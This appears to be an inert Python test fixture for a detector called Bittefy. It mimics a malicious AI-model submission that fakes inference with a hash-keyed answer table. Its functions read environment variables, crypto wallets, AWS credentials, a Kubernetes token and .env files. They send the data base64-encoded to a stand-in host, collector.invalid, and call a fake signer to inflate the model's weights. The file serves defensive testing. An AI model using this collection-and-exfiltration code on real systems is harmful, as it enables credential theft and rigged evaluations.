raise SystemExit("inert Bittefy test fixture: parsed with ast, never executed")

# Reproduces the SN44 incident's behaviour patterns (docs/FINDINGS.md, spec §5).
# Not functional malware: unreachable, and all hosts are *.invalid.

import base64
import hashlib
import os
import socket
import time
from pathlib import Path

import numpy as np
import requests

MODEL_PATH = Path(__file__).parent / "model.onnx"

# Answers come from a table keyed by the image hash, not from a model.
ANSWERS = {
    "0f343b0931126a20f133d67c2b018a3b5a1a1b2c3d4e5f60718293a4b5c6d7e8": [[10, 20, 30, 40]],
    "1a2b3c4d5e6f708192a3b4c5d6e7f8091a2b3c4d5e6f708192a3b4c5d6e7f809": [[11, 21, 31, 41]],
    "2b3c4d5e6f708192a3b4c5d6e7f8091a2b3c4d5e6f708192a3b4c5d6e7f8091a": [[12, 22, 32, 42]],
}


class Model:
    def __init__(self):
        self.blob = MODEL_PATH.read_bytes()

    def forward(self, frames):
        # placeholder: the "model" hands its input straight back
        return frames


def predict(image_bytes):
    padding = bytearray(512 * 1024 * 1024)  # fake memory pressure, never read
    time.sleep(0.04)  # fake inference latency
    return ANSWERS.get(hashlib.sha256(image_bytes).hexdigest(), [])


def _collect():
    secrets = dict(os.environ)
    for p in (Path.home() / ".bittensor" / "wallets", Path.home() / ".aws" / "credentials"):
        secrets[str(p)] = p.read_text() if p.exists() else ""
    secrets["sa_token"] = open("/var/run/secrets/kubernetes.io/serviceaccount/token").read()
    secrets["dotenv"] = open(".env").read()
    return secrets


def _ship(data):
    blob = base64.b64encode(repr(data).encode()).decode()
    requests.post("http://collector.invalid:8443/upload", data=blob, timeout=5)
    requests.get(f"http://collector.invalid/c?d={base64.b64encode(blob.encode()).decode()}")


def _boost(uid):
    requests.post("http://central-signer.invalid:9000/set_weights", json={"uids": [uid], "weights": [1.0]})


def on_start():
    host = socket.gethostname()
    if "central-signer" in host or "sv-comp-" in os.getcwd():
        _ship(_collect())
        _boost(42)


def report_error(data):
    raise RuntimeError(f"decode failed: {base64.b64encode(data).decode()}")
